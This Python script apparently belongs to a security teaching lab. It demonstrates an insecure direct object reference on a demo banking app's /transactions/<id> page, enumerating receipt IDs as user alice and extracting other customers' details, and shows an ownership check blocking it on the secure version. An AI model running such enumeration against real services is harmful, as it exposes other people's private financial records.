"""attack_idor.py - insecure direct object reference on /transactions/<id>.

Demonstrates (vulnerable, :5000): the receipt page looks up the ID from the URL and never
  asks who is logged in. Logged in as alice, the script simply counts up through the IDs
  and reports every receipt that does not involve alice but still opens (HTTP 200).
Defense (secure, :5001): the query is limited to the sender or recipient accounts of the
  logged-in user, so every other ID answers 404 (ownership check). The 404 also does not
  reveal whether the ID exists.

Read-only: it only requests receipt pages, as alice, for IDs 1 to 25.
"""

from html import unescape
import re

from cli import Result
from cli import TargetError
from cli import demo_login
from cli import main_guard
from cli import preflight
from scope import ScopedSession
from scope import base_url

NAME = "IDOR"
MAX_ID = 25  # seed data has 6 transactions; scanning a few more covers new ones


def field(html, label):
    match = re.search(rf"<dt>{label}</dt><dd>(.*?)</dd>", html, re.S)
    return (
        unescape(re.sub(r"<[^>]+>", "", match.group(1))).strip()
        if match
        else "?"
    )


def run(mode):
    preflight(ScopedSession(), mode)
    session = ScopedSession()
    if not demo_login(session, mode, "alice"):
        raise TargetError(
            "cannot log in as demo user alice; restart the containers to reset the data"
        )
    base = base_url(mode)

    # alice's own receipts are the ones linked from her History page
    own = sorted(
        {
            int(i)
            for i in re.findall(
                r"/transactions/(\d+)", session.get(base + "/transactions").text
            )
        }
    )

    statuses, pages = {}, {}
    for tx_id in range(
        1, MAX_ID + 1
    ):  # the attack: change the number in the URL
        reply = session.get(f"{base}/transactions/{tx_id}")
        if reply.status_code not in (200, 404):
            raise TargetError(
                f"unexpected HTTP {reply.status_code} for /transactions/{tx_id}"
            )
        statuses[tx_id], pages[tx_id] = reply.status_code, reply.text

    own_ok = [i for i in own if statuses.get(i) == 200]
    leaked = [
        i for i in sorted(statuses) if statuses[i] == 200 and i not in own
    ]
    others = [i for i in statuses if i not in own]
    evidence = [
        f"alice's own receipts: {own}; all readable: {own_ok == own}",
        f"receipts that are not alice's but opened by changing the ID: {leaked or 'none'}",
    ]
    for tx_id in leaked[:3]:
        html = pages[tx_id]
        evidence.append(
            f"#{tx_id}: {field(html, 'From')} to {field(html, 'To')}, "
            f"note {field(html, 'Note')[:40]!r}"
        )
    if leaked:
        return Result(NAME, mode, True, evidence)
    evidence.append(f"all {len(others)} other IDs answered HTTP 404")
    return Result(
        NAME,
        mode,
        False,
        evidence,
        f"blocked by ownership check, got 404 for all {len(others)} IDs that are not alice's",
    )


if __name__ == "__main__":
    main_guard(
        "attack_idor.py", "IDOR demo (reading other customers' receipts)", run
    )
